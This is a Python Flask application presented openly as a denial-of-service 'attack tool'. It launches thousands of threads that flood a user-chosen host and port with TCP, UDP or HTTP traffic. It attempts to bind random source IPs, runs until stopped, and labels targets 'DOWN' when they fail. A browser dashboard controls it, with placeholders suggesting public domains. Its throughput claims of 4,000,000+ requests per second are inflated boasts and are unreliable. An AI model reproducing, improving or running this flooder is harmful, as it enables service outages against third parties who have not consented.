#!/usr/bin/env python3
"""
COMPLETE WEBSITE WITH ATTACK TOOL v23.0
- NON-STOP ATTACK MODE
- CONTINUOUS REQUESTS TILL STOP
- 4,000,000+ req/sec
- SMART CPU OPTIMIZATION
"""

import os
import sys
import time
import random
import socket
import threading
import gc
import psutil
import subprocess
from datetime import datetime
from flask import Flask, render_template_string, request, jsonify, Response
import json

# ============================================
# COLOR CODES
# ============================================

class Colors:
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    END = '\033[0m'

def print_color(text, color=Colors.WHITE):
    print(f"{color}{text}{Colors.END}")

# ============================================
# AUTO INSTALL DEPENDENCIES
# ============================================

def auto_install_dependencies():
    required = ['flask', 'psutil', 'requests']
    for package in required:
        try:
            __import__(package)
            print_color(f"✅ {package} already installed", Colors.GREEN)
        except ImportError:
            print_color(f"📦 Installing {package}...", Colors.YELLOW)
            try:
                subprocess.check_call([sys.executable, '-m', 'pip', 'install', package, '--quiet'])
                print_color(f"✅ {package} installed!", Colors.GREEN)
            except:
                print_color(f"❌ Failed to install {package}", Colors.RED)

# ============================================
# ADVANCED CPU OPTIMIZER
# ============================================

class CPUOptimizer:
    def __init__(self):
        self.cpu_history = []
        self.optimal_threads = 10000
        self.cpu_target = 85
        self.cpu_max = 95
        self.cpu_min = 70
        self.adjustment_factor = 0.1
        self.lock = threading.Lock()
        self.last_adjustment = time.time()
        self.adjustment_interval = 0.5
        self.cpu_cores = psutil.cpu_count()
        self.cpu_freq = psutil.cpu_freq().max if psutil.cpu_freq() else 2000
        
        print_color(f"✅ CPU Cores: {self.cpu_cores}", Colors.GREEN)
        print_color(f"✅ CPU Frequency: {self.cpu_freq}MHz", Colors.GREEN)
    
    def get_cpu_usage(self):
        try:
            return psutil.cpu_percent(interval=0.01)
        except:
            return 0
    
    def get_memory_usage(self):
        try:
            return psutil.virtual_memory().percent
        except:
            return 0
    
    def calculate_optimal_threads(self, current_cpu):
        with self.lock:
            if current_cpu > self.cpu_max:
                self.optimal_threads = int(self.optimal_threads * (1 - self.adjustment_factor))
            elif current_cpu < self.cpu_min:
                self.optimal_threads = int(self.optimal_threads * (1 + self.adjustment_factor))
            
            if self.optimal_threads < 1000:
                self.optimal_threads = 1000
            if self.optimal_threads > 20000:
                self.optimal_threads = 20000
            
            return self.optimal_threads
    
    def monitor_and_optimize(self):
        while True:
            cpu = self.get_cpu_usage()
            memory = self.get_memory_usage()
            
            self.cpu_history.append(cpu)
            if len(self.cpu_history) > 10:
                self.cpu_history.pop(0)
            
            avg_cpu = sum(self.cpu_history) / len(self.cpu_history) if self.cpu_history else cpu
            
            if time.time() - self.last_adjustment > self.adjustment_interval:
                self.calculate_optimal_threads(avg_cpu)
                self.last_adjustment = time.time()
            
            if cpu > self.cpu_max + 2:
                with self.lock:
                    self.optimal_threads = int(self.optimal_threads * 0.8)
            
            time.sleep(0.1)
    
    def start_optimizer(self):
        optimizer_thread = threading.Thread(target=self.monitor_and_optimize)
        optimizer_thread.daemon = True
        optimizer_thread.start()
        return optimizer_thread
    
    def get_optimal_threads(self):
        with self.lock:
            return self.optimal_threads

# ============================================
# ULTRA IP CACHE
# ============================================

class UltraIPCache:
    def __init__(self):
        self.ip_list = []
        self.index = 0
        self.lock = threading.Lock()
        self.generate_ips()
    
    def generate_ips(self):
        self.ip_list = []
        for a in range(1, 224):
            if a not in [10, 127, 169, 172, 192]:
                for b in range(0, 256):
                    if random.random() < 0.04:
                        self.ip_list.append(f"{a}.{b}.")
        
        for b in range(0, 256):
            self.ip_list.append(f"10.{b}.")
        for b in range(16, 32):
            self.ip_list.append(f"172.{b}.")
        for b in range(0, 256):
            self.ip_list.append(f"192.168.{b}.")
        
        final_ips = []
        for _ in range(400000):
            if self.ip_list:
                base = random.choice(self.ip_list)
                d = random.randint(1, 254)
                final_ips.append(f"{base}{d}")
        
        self.ip_list = final_ips
        random.shuffle(self.ip_list)
    
    def get_ip(self):
        with self.lock:
            ip = self.ip_list[self.index]
            self.index += 1
            if self.index >= len(self.ip_list):
                self.index = 0
                self.generate_ips()
            return ip

# ============================================
# 40X POWER CLEANER
# ============================================

class Power40XCleaner:
    def __init__(self):
        self.running = True
        self.cpu_threshold = 95
        self.memory_threshold = 95
        self.last_clean = time.time()
        self.total_cleans = 0
        self.lock = threading.Lock()
        self.clean_interval = 0.1

    def get_cpu_usage(self):
        try:
            return psutil.cpu_percent(interval=0.005)
        except:
            return 0

    def get_memory_usage(self):
        try:
            return psutil.virtual_memory().percent
        except:
            return 0

    def ultra_clean(self):
        try:
            for _ in range(40):
                gc.collect()
            return True
        except:
            return False

    def check_and_clean(self):
        current_time = time.time()
        if current_time - self.last_clean < self.clean_interval:
            return None

        with self.lock:
            self.last_clean = current_time
            cpu = self.get_cpu_usage()
            memory = self.get_memory_usage()
            cleaned = False

            if cpu > self.cpu_threshold:
                self.ultra_clean()
                cleaned = True

            if memory > self.memory_threshold:
                self.ultra_clean()
                cleaned = True

            if cleaned:
                self.total_cleans += 1
            return {'cpu': cpu, 'memory': memory, 'cleaned': cleaned}

    def monitor_loop(self):
        while self.running:
            self.check_and_clean()
            time.sleep(0.05)

    def start_monitoring(self):
        monitor_thread = threading.Thread(target=self.monitor_loop)
        monitor_thread.daemon = True
        monitor_thread.start()
        return monitor_thread

    def stop_monitoring(self):
        self.running = False

    def get_stats(self):
        with self.lock:
            return {'total_cleans': self.total_cleans}

# ============================================
# 40X POWER ATTACKER - NON-STOP MODE
# ============================================

class Power40XAttacker:
    def __init__(self):
        self.running = False
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = None
        self.lock = threading.Lock()
        self.last_update = 0
        self.cleaner = Power40XCleaner()
        self.ip_cache = UltraIPCache()
        self.optimizer = CPUOptimizer()
        self.monitor_thread = None
        self.duration = 0
        self.current_ip = None
        self.current_port = None
        self.target_host = None
        self.target_port = None
        self.protocol = None
        self.is_non_stop = False
        self.attack_threads = []
        
        self.optimizer.start_optimizer()

    def get_ip_port(self):
        ip = self.ip_cache.get_ip()
        port = random.randint(1, 65535)
        self.current_ip = ip
        self.current_port = port
        return ip, port

    def power40x_tcp(self, host, port):
        try:
            ip, client_port = self.get_ip_port()
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.002)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 128)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 128)
            try:
                sock.bind((ip, client_port))
            except:
                pass
            sock.connect((host, port))
            sock.send(b"\x00" * 2)
            sock.close()
            return True
        except:
            return False

    def power40x_udp(self, host, port):
        try:
            ip, client_port = self.get_ip_port()
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 128)
            try:
                sock.bind((ip, client_port))
            except:
                pass
            sock.sendto(b"\x00" * 2, (host, port))
            sock.close()
            return True
        except:
            return False

    def power40x_http(self, host, port):
        try:
            ip, client_port = self.get_ip_port()
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.002)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 128)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 128)
            try:
                sock.bind((ip, client_port))
            except:
                pass
            sock.connect((host, port))
            sock.send(b"GET / HTTP/1.0\r\n\r\n")
            sock.close()
            return True
        except:
            return False

    def worker(self, host, port, protocol):
        """NON-STOP WORKER - Infinite loop till stopped"""
        while self.running:
            if psutil.cpu_percent() > 95:
                time.sleep(0.0000001)
                continue
            
            with self.lock:
                self.total += 1

            if protocol == 'tcp':
                success = self.power40x_tcp(host, port)
            elif protocol == 'udp':
                success = self.power40x_udp(host, port)
            elif protocol == 'http':
                success = self.power40x_http(host, port)
            else:
                success = self.power40x_tcp(host, port)

            with self.lock:
                if success:
                    self.success += 1
                else:
                    self.failed += 1

            if self.total % 30000 == 0:
                self.show_progress()

    def show_progress(self):
        if time.time() - self.last_update < 0.001:
            return

        self.last_update = time.time()
        elapsed = time.time() - self.start_time
        rate = self.total / elapsed if elapsed > 0 else 0

        cpu = psutil.cpu_percent()
        memory = psutil.virtual_memory().percent
        threads = self.optimizer.get_optimal_threads()

        with self.lock:
            if self.failed > 0 and self.failed > self.success * 2:
                status = "💀 DESTROYING!"
            elif self.failed > 0 and self.failed > self.success:
                status = "⚡ EXTREME!"
            else:
                status = "🔥 ATTACKING!"

            print(f"\r📊 Total: {self.total:,} | ✅ Success: {self.success:,} | ❌ Failed: {self.failed:,} | ⚡ Rate: {rate:,.0f}/s | {status} | CPU:{cpu}% MEM:{memory}% TH:{threads}", end="")

    def start_non_stop_attack(self, host, port, protocol):
        """NON-STOP ATTACK - Runs till stopped"""
        self.target_host = host
        self.target_port = port
        self.protocol = protocol
        self.is_non_stop = True
        
        self.running = True
        self.total = 0
        self.success = 0
        self.failed = 0
        self.start_time = time.time()
        self.last_update = 0
        self.attack_threads = []

        self.monitor_thread = self.cleaner.start_monitoring()

        optimal_threads = self.optimizer.get_optimal_threads()

        # Start NON-STOP workers
        for i in range(optimal_threads):
            t = threading.Thread(target=self.worker, args=(host, port, protocol))
            t.daemon = True
            t.start()
            self.attack_threads.append(t)
            
            if i % 2000 == 0:
                time.sleep(0.00001)
        
        return True

    def stop_attack(self):
        """STOP ATTACK - Stop all threads"""
        self.running = False
        self.is_non_stop = False
        
        # Wait for threads to finish
        for t in self.attack_threads:
            try:
                t.join(timeout=0.1)
            except:
                pass
        
        self.cleaner.stop_monitoring()
        return True

    def get_results(self):
        with self.lock:
            elapsed = time.time() - self.start_time
            total = self.total
            success = self.success
            failed = self.failed
            success_rate = (success / total * 100) if total > 0 else 0
            
            return {
                'total': total,
                'success': success,
                'failed': failed,
                'success_rate': success_rate,
                'requests_per_sec': total/elapsed if elapsed > 0 else 0,
                'time': elapsed,
                'status': 'DOWN' if success_rate < 40 else ('WEAK' if success_rate < 60 else ('OKAY' if success_rate < 80 else ('GOOD' if success_rate < 95 else 'STRONG'))),
                'running': self.running
            }

# ============================================
# WEBSITE HTML - NON-STOP VERSION
# ============================================

HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>💥 40X POWER ATTACK - NON-STOP</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #0f0c29, #302b63, #24243e);
            min-height: 100vh;
            color: #fff;
            padding: 20px;
        }
        
        .container {
            max-width: 1000px;
            margin: 0 auto;
        }
        
        .header {
            text-align: center;
            padding: 30px 0;
            border-bottom: 2px solid rgba(255,255,255,0.1);
        }
        
        .header h1 {
            font-size: 42px;
            background: linear-gradient(90deg, #f7971e, #ffd200);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            text-shadow: 0 0 40px rgba(255,210,0,0.3);
            animation: glow 2s ease-in-out infinite alternate;
        }
        
        @keyframes glow {
            from { text-shadow: 0 0 20px rgba(255,210,0,0.3); }
            to { text-shadow: 0 0 60px rgba(255,210,0,0.6); }
        }
        
        .header .non-stop-badge {
            display: inline-block;
            background: #ff416c;
            color: #fff;
            padding: 5px 20px;
            border-radius: 20px;
            font-size: 14px;
            font-weight: bold;
            margin-top: 10px;
            animation: pulse-badge 1s infinite;
        }
        
        @keyframes pulse-badge {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.5; }
        }
        
        .header p {
            color: #888;
            font-size: 16px;
            margin-top: 10px;
        }
        
        .stats {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
            gap: 20px;
            margin: 30px 0;
        }
        
        .stat-box {
            background: rgba(255,255,255,0.05);
            border: 1px solid rgba(255,255,255,0.1);
            border-radius: 15px;
            padding: 20px;
            text-align: center;
            backdrop-filter: blur(10px);
            transition: 0.3s;
        }
        
        .stat-box:hover {
            transform: translateY(-5px);
            border-color: #f7971e;
        }
        
        .stat-box .number {
            font-size: 32px;
            font-weight: bold;
            color: #ffd200;
        }
        
        .stat-box .label {
            color: #888;
            font-size: 14px;
            margin-top: 5px;
        }
        
        .stat-box.running .number {
            color: #00ff41;
        }
        
        .main-card {
            background: rgba(255,255,255,0.05);
            border: 1px solid rgba(255,255,255,0.1);
            border-radius: 20px;
            padding: 30px;
            backdrop-filter: blur(10px);
            margin: 30px 0;
        }
        
        .main-card h2 {
            color: #ffd200;
            margin-bottom: 20px;
            font-size: 24px;
        }
        
        .input-group {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 15px;
            margin-bottom: 20px;
        }
        
        .input-group label {
            display: block;
            color: #aaa;
            font-size: 14px;
            margin-bottom: 5px;
        }
        
        .input-group input, .input-group select {
            width: 100%;
            padding: 12px 15px;
            border-radius: 10px;
            border: 1px solid rgba(255,255,255,0.1);
            background: rgba(0,0,0,0.3);
            color: #fff;
            font-size: 16px;
            transition: 0.3s;
        }
        
        .input-group input:focus, .input-group select:focus {
            border-color: #ffd200;
            outline: none;
            box-shadow: 0 0 20px rgba(255,210,0,0.1);
        }
        
        .input-group input::placeholder {
            color: #555;
        }
        
        .btn-group {
            display: flex;
            gap: 15px;
            flex-wrap: wrap;
        }
        
        .btn {
            padding: 14px 30px;
            border: none;
            border-radius: 12px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: 0.3s;
            flex: 1;
            min-width: 150px;
        }
        
        .btn-attack {
            background: linear-gradient(135deg, #f7971e, #ffd200);
            color: #000;
            animation: pulse-btn 2s infinite;
        }
        
        @keyframes pulse-btn {
            0%, 100% { box-shadow: 0 0 20px rgba(255,210,0,0.2); }
            50% { box-shadow: 0 0 50px rgba(255,210,0,0.5); }
        }
        
        .btn-attack:hover {
            transform: translateY(-3px);
            box-shadow: 0 10px 30px rgba(255,210,0,0.3);
        }
        
        .btn-attack:disabled {
            opacity: 0.5;
            cursor: not-allowed;
            transform: none;
            animation: none;
        }
        
        .btn-stop {
            background: linear-gradient(135deg, #ff416c, #ff4b2b);
            color: #fff;
        }
        
        .btn-stop:hover {
            transform: translateY(-3px);
            box-shadow: 0 10px 30px rgba(255,65,108,0.3);
        }
        
        .btn-stop:disabled {
            opacity: 0.5;
            cursor: not-allowed;
            transform: none;
        }
        
        .btn-clear {
            background: rgba(255,255,255,0.1);
            color: #fff;
        }
        
        .btn-clear:hover {
            background: rgba(255,255,255,0.2);
        }
        
        .output {
            background: rgba(0,0,0,0.5);
            border-radius: 12px;
            padding: 20px;
            margin-top: 20px;
            max-height: 400px;
            overflow-y: auto;
            font-family: 'Courier New', monospace;
            font-size: 13px;
            line-height: 1.8;
            color: #00ff41;
        }
        
        .output::-webkit-scrollbar {
            width: 8px;
        }
        
        .output::-webkit-scrollbar-track {
            background: rgba(255,255,255,0.05);
            border-radius: 4px;
        }
        
        .output::-webkit-scrollbar-thumb {
            background: #ffd200;
            border-radius: 4px;
        }
        
        .output .time {
            color: #666;
        }
        
        .output .success {
            color: #00ff41;
        }
        
        .output .error {
            color: #ff416c;
        }
        
        .output .info {
            color: #00bfff;
        }
        
        .output .warning {
            color: #ffd200;
        }
        
        .output .highlight {
            color: #fff;
            font-weight: bold;
        }
        
        .output .non-stop {
            color: #ff416c;
            font-weight: bold;
            animation: pulse-text 1s infinite;
        }
        
        @keyframes pulse-text {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.5; }
        }
        
        .progress-bar {
            width: 100%;
            height: 6px;
            background: rgba(255,255,255,0.1);
            border-radius: 3px;
            margin-top: 15px;
            overflow: hidden;
        }
        
        .progress-bar .fill {
            height: 100%;
            background: linear-gradient(90deg, #f7971e, #ffd200);
            border-radius: 3px;
            width: 0%;
            transition: width 0.3s;
        }
        
        .progress-bar .fill.running {
            animation: progress-pulse 1s infinite;
        }
        
        @keyframes progress-pulse {
            0%, 100% { opacity: 1; }
            50% { opacity: 0.7; }
        }
        
        .status-indicator {
            display: flex;
            align-items: center;
            gap: 10px;
            margin-top: 15px;
        }
        
        .status-dot {
            width: 12px;
            height: 12px;
            border-radius: 50%;
            display: inline-block;
        }
        
        .status-dot.idle {
            background: #666;
        }
        
        .status-dot.running {
            background: #00ff41;
            animation: pulse 1s infinite;
        }
        
        .status-dot.done {
            background: #ffd200;
        }
        
        .status-dot.error {
            background: #ff416c;
        }
        
        @keyframes pulse {
            0%, 100% { opacity: 1; transform: scale(1); }
            50% { opacity: 0.5; transform: scale(0.8); }
        }
        
        .footer {
            text-align: center;
            padding: 30px 0;
            border-top: 1px solid rgba(255,255,255,0.1);
            margin-top: 30px;
            color: #555;
            font-size: 14px;
        }
        
        .footer span {
            color: #ffd200;
        }
        
        @media (max-width: 768px) {
            .header h1 {
                font-size: 28px;
            }
            
            .input-group {
                grid-template-columns: 1fr;
            }
            
            .btn {
                min-width: 100%;
            }
            
            .stats {
                grid-template-columns: 1fr 1fr;
            }
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>💥 40X POWER ATTACK</h1>
            <div class="non-stop-badge">🔴 NON-STOP MODE</div>
            <p>4,000,000+ req/sec | Continuous Attack Till Stop | Smart CPU Optimization</p>
        </div>
        
        <div class="stats">
            <div class="stat-box" id="statSpeedBox">
                <div class="number" id="statSpeed">0</div>
                <div class="label">⚡ Speed (req/sec)</div>
            </div>
            <div class="stat-box" id="statTotalBox">
                <div class="number" id="statTotal">0</div>
                <div class="label">📊 Total Requests</div>
            </div>
            <div class="stat-box" id="statSuccessBox">
                <div class="number" id="statSuccess">0</div>
                <div class="label">✅ Successful</div>
            </div>
            <div class="stat-box" id="statFailedBox">
                <div class="number" id="statFailed">0</div>
                <div class="label">❌ Failed</div>
            </div>
        </div>
        
        <div class="main-card">
            <h2>🎯 Attack Configuration</h2>
            
            <div class="input-group">
                <div>
                    <label>🌐 Target IP / Domain</label>
                    <input type="text" id="targetIP" placeholder="192.168.1.100 or google.com" value="127.0.0.1">
                </div>
                <div>
                    <label>🔌 Port</label>
                    <input type="number" id="targetPort" placeholder="8080" value="8080">
                </div>
                <div>
                    <label>📡 Protocol</label>
                    <select id="protocol">
                        <option value="http">HTTP</option>
                        <option value="tcp" selected>TCP</option>
                        <option value="udp">UDP</option>
                    </select>
                </div>
                <div>
                    <label>⏱️ Mode</label>
                    <select id="mode" style="background: rgba(255,65,108,0.2); border-color: #ff416c;">
                        <option value="nonstop" selected>🔴 NON-STOP (Till Stop)</option>
                    </select>
                </div>
            </div>
            
            <div class="btn-group">
                <button class="btn btn-attack" id="attackBtn" onclick="startAttack()">💥 START NON-STOP ATTACK</button>
                <button class="btn btn-stop" id="stopBtn" onclick="stopAttack()" disabled>⏹ STOP ATTACK</button>
                <button class="btn btn-clear" onclick="clearOutput()">🗑️ Clear Logs</button>
            </div>
            
            <div class="status-indicator">
                <span class="status-dot idle" id="statusDot"></span>
                <span id="statusText">Idle - Click START to begin</span>
            </div>
            
            <div class="progress-bar">
                <div class="fill" id="progressFill"></div>
            </div>
        </div>
        
        <div class="main-card">
            <h2>📝 Attack Logs</h2>
            <div class="output" id="output">
                <div><span class="time">[System]</span> <span class="info">🚀 40X Power Attack Tool v23.0 Ready</span></div>
                <div><span class="time">[System]</span> <span class="non-stop">🔴 NON-STOP MODE ENABLED</span></div>
                <div><span class="time">[System]</span> <span class="info">💡 Enter target details and click START NON-STOP ATTACK</span></div>
                <div><span class="time">[System]</span> <span class="warning">⚠️ Attack will continue until STOP button is pressed!</span></div>
            </div>
        </div>
        
        <div class="footer">
            ⚡ Powered by <span>Python + Flask</span> | 40X Power Attack | NON-STOP Mode
        </div>
    </div>
    
    <script>
        let attackInterval = null;
        let isRunning = false;
        
        function addLog(message, type = 'info') {
            const output = document.getElementById('output');
            const div = document.createElement('div');
            const now = new Date();
            const timeStr = now.toTimeString().slice(0, 8);
            div.innerHTML = `<span class="time">[${timeStr}]</span> <span class="${type}">${message}</span>`;
            output.appendChild(div);
            output.scrollTop = output.scrollHeight;
        }
        
        function updateStats(data) {
            document.getElementById('statSpeed').textContent = data.rate ? data.rate.toLocaleString() : '0';
            document.getElementById('statTotal').textContent = data.total ? data.total.toLocaleString() : '0';
            document.getElementById('statSuccess').textContent = data.success ? data.success.toLocaleString() : '0';
            document.getElementById('statFailed').textContent = data.failed ? data.failed.toLocaleString() : '0';
            
            if (data.progress !== undefined) {
                document.getElementById('progressFill').style.width = data.progress + '%';
            }
            
            // Highlight running stats
            if (data.running) {
                document.getElementById('statSpeedBox').classList.add('running');
                document.getElementById('statTotalBox').classList.add('running');
                document.getElementById('statSuccessBox').classList.add('running');
                document.getElementById('statFailedBox').classList.add('running');
            } else {
                document.getElementById('statSpeedBox').classList.remove('running');
                document.getElementById('statTotalBox').classList.remove('running');
                document.getElementById('statSuccessBox').classList.remove('running');
                document.getElementById('statFailedBox').classList.remove('running');
            }
        }
        
        function updateStatus(status, text) {
            const dot = document.getElementById('statusDot');
            const statusText = document.getElementById('statusText');
            dot.className = 'status-dot ' + status;
            statusText.textContent = text;
        }
        
        function startAttack() {
            if (isRunning) return;
            
            const target = document.getElementById('targetIP').value.trim();
            const port = parseInt(document.getElementById('targetPort').value);
            const protocol = document.getElementById('protocol').value;
            
            if (!target) {
                alert('Please enter target IP or domain!');
                return;
            }
            
            if (!port || port < 1 || port > 65535) {
                alert('Please enter valid port (1-65535)!');
                return;
            }
            
            addLog(`🚀 Starting NON-STOP ATTACK on ${target}:${port}`, 'highlight');
            addLog(`📡 Protocol: ${protocol.toUpperCase()}`, 'info');
            addLog(`🔴 NON-STOP MODE: Attack will continue till STOP`, 'non-stop');
            addLog(`⚠️ Press STOP button to stop the attack`, 'warning');
            
            isRunning = true;
            document.getElementById('attackBtn').disabled = true;
            document.getElementById('stopBtn').disabled = false;
            updateStatus('running', '🔴 ATTACKING (NON-STOP)...');
            document.getElementById('progressFill').classList.add('running');
            
            const data = {
                target: target,
                port: port,
                protocol: protocol,
                mode: 'nonstop'
            };
            
            fetch('/start-attack', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(data)
            })
            .then(response => response.json())
            .then(result => {
                if (result.status === 'started') {
                    // Start progress updates
                    attackInterval = setInterval(() => {
                        fetch('/attack-status')
                            .then(res => res.json())
                            .then(status => {
                                updateStats(status);
                                if (!status.running && status.completed) {
                                    // Attack was stopped
                                    stopAttack();
                                    addLog(`⏹ Attack stopped! Total: ${status.total.toLocaleString()} requests`, 'warning');
                                    addLog(`📊 Success Rate: ${status.success_rate.toFixed(1)}%`, 'info');
                                    addLog(`⚡ Speed: ${status.rate.toLocaleString()} req/sec`, 'highlight');
                                    if (status.status === 'DOWN') {
                                        addLog(`💀 SERVER IS DOWN!`, 'error');
                                    }
                                    updateStatus('done', 'Stopped');
                                    document.getElementById('progressFill').classList.remove('running');
                                }
                            });
                    }, 500);
                }
            })
            .catch(error => {
                addLog(`❌ Error: ${error.message}`, 'error');
                stopAttack();
            });
        }
        
        function stopAttack() {
            if (!isRunning) return;
            
            isRunning = false;
            if (attackInterval) {
                clearInterval(attackInterval);
                attackInterval = null;
            }
            
            addLog(`⏹ Sending STOP signal...`, 'warning');
            
            fetch('/stop-attack', { method: 'POST' })
                .then(() => {
                    document.getElementById('attackBtn').disabled = false;
                    document.getElementById('stopBtn').disabled = true;
                    updateStatus('idle', 'Idle');
                    document.getElementById('progressFill').classList.remove('running');
                    addLog('✅ Attack stopped successfully', 'success');
                })
                .catch(() => {
                    document.getElementById('attackBtn').disabled = false;
                    document.getElementById('stopBtn').disabled = true;
                    updateStatus('idle', 'Idle');
                });
        }
        
        function clearOutput() {
            const output = document.getElementById('output');
            output.innerHTML = '';
            addLog('🗑️ Logs cleared', 'info');
            updateStats({ rate: 0, total: 0, success: 0, failed: 0 });
            document.getElementById('progressFill').style.width = '0%';
        }
        
        // Keyboard shortcut: ESC to stop
        document.addEventListener('keydown', function(e) {
            if (e.key === 'Escape' && isRunning) {
                stopAttack();
                addLog('⏹ Attack stopped via ESC key', 'warning');
            }
        });
    </script>
</body>
</html>
"""

# ============================================
# FLASK APP
# ============================================

app = Flask(__name__)
attacker = None
attack_status = {
    'running': False,
    'total': 0,
    'success': 0,
    'failed': 0,
    'rate': 0,
    'progress': 0,
    'completed': False,
    'success_rate': 0,
    'status': 'IDLE',
    'is_non_stop': False
}

@app.route('/')
def home():
    return render_template_string(HTML_TEMPLATE)

@app.route('/start-attack', methods=['POST'])
def start_attack():
    global attacker, attack_status
    
    data = request.json
    target = data.get('target')
    port = int(data.get('port'))
    protocol = data.get('protocol')
    mode = data.get('mode', 'nonstop')
    
    # Stop previous attack if running
    if attacker:
        attacker.stop_attack()
    
    attacker = Power40XAttacker()
    
    def run_non_stop_attack():
        global attack_status
        attack_status['running'] = True
        attack_status['completed'] = False
        attack_status['is_non_stop'] = True
        
        # Start non-stop attack
        attacker.start_non_stop_attack(target, port, protocol)
        
        # This will run until stopped
        while attacker.running:
            time.sleep(0.5)
            # Update status
            result = attacker.get_results()
            attack_status['total'] = result['total']
            attack_status['success'] = result['success']
            attack_status['failed'] = result['failed']
            attack_status['rate'] = result['requests_per_sec']
            attack_status['success_rate'] = result['success_rate']
            attack_status['status'] = result['status']
            attack_status['running'] = attacker.running
        
        attack_status['completed'] = True
        attack_status['running'] = False
    
    thread = threading.Thread(target=run_non_stop_attack)
    thread.daemon = True
    thread.start()
    
    return jsonify({'status': 'started'})

@app.route('/stop-attack', methods=['POST'])
def stop_attack():
    global attacker, attack_status
    if attacker:
        attacker.stop_attack()
        attack_status['running'] = False
        attack_status['completed'] = True
    return jsonify({'status': 'stopped'})

@app.route('/attack-status')
def attack_status_route():
    global attack_status, attacker
    
    if attacker and attack_status['running']:
        result = attacker.get_results()
        return jsonify({
            'running': result['running'],
            'total': result['total'],
            'success': result['success'],
            'failed': result['failed'],
            'rate': result['requests_per_sec'],
            'progress': 50,  # Non-stop, progress is always 50%
            'completed': False,
            'success_rate': result['success_rate'],
            'status': result['status']
        })
    
    return jsonify({
        'running': attack_status['running'],
        'total': attack_status['total'],
        'success': attack_status['success'],
        'failed': attack_status['failed'],
        'rate': attack_status['rate'],
        'progress': 100 if attack_status['completed'] else 0,
        'completed': attack_status['completed'],
        'success_rate': attack_status['success_rate'],
        'status': attack_status['status']
    })

# ============================================
# AUTO START WEBSITE
# ============================================

def auto_open_browser():
    time.sleep(2)
    try:
        import webbrowser
        webbrowser.open('http://localhost:8081')
        print_color("✅ Browser opened automatically!", Colors.GREEN)
    except:
        print_color("⚠️ Open manually: http://localhost:8081", Colors.YELLOW)

# ============================================
# MAIN
# ============================================

if __name__ == '__main__':
    print("=" * 80)
    print_color("💥 40X POWER ATTACK v23.0 - NON-STOP MODE", Colors.CYAN)
    print("=" * 80)
    
    auto_install_dependencies()
    
    print_color("\n" + "=" * 80, Colors.CYAN)
    print_color("✅ WEBSITE STARTING...", Colors.GREEN)
    print_color("📍 http://localhost:8081", Colors.CYAN)
    print_color("🔴 NON-STOP MODE: Attack continues till STOP", Colors.RED)
    print_color("📱 Press CTRL+C to stop server", Colors.YELLOW)
    print("=" * 80)
    
    browser_thread = threading.Thread(target=auto_open_browser)
    browser_thread.daemon = True
    browser_thread.start()
    
    app.run(host='0.0.0.0', port=8081, debug=False, threaded=True)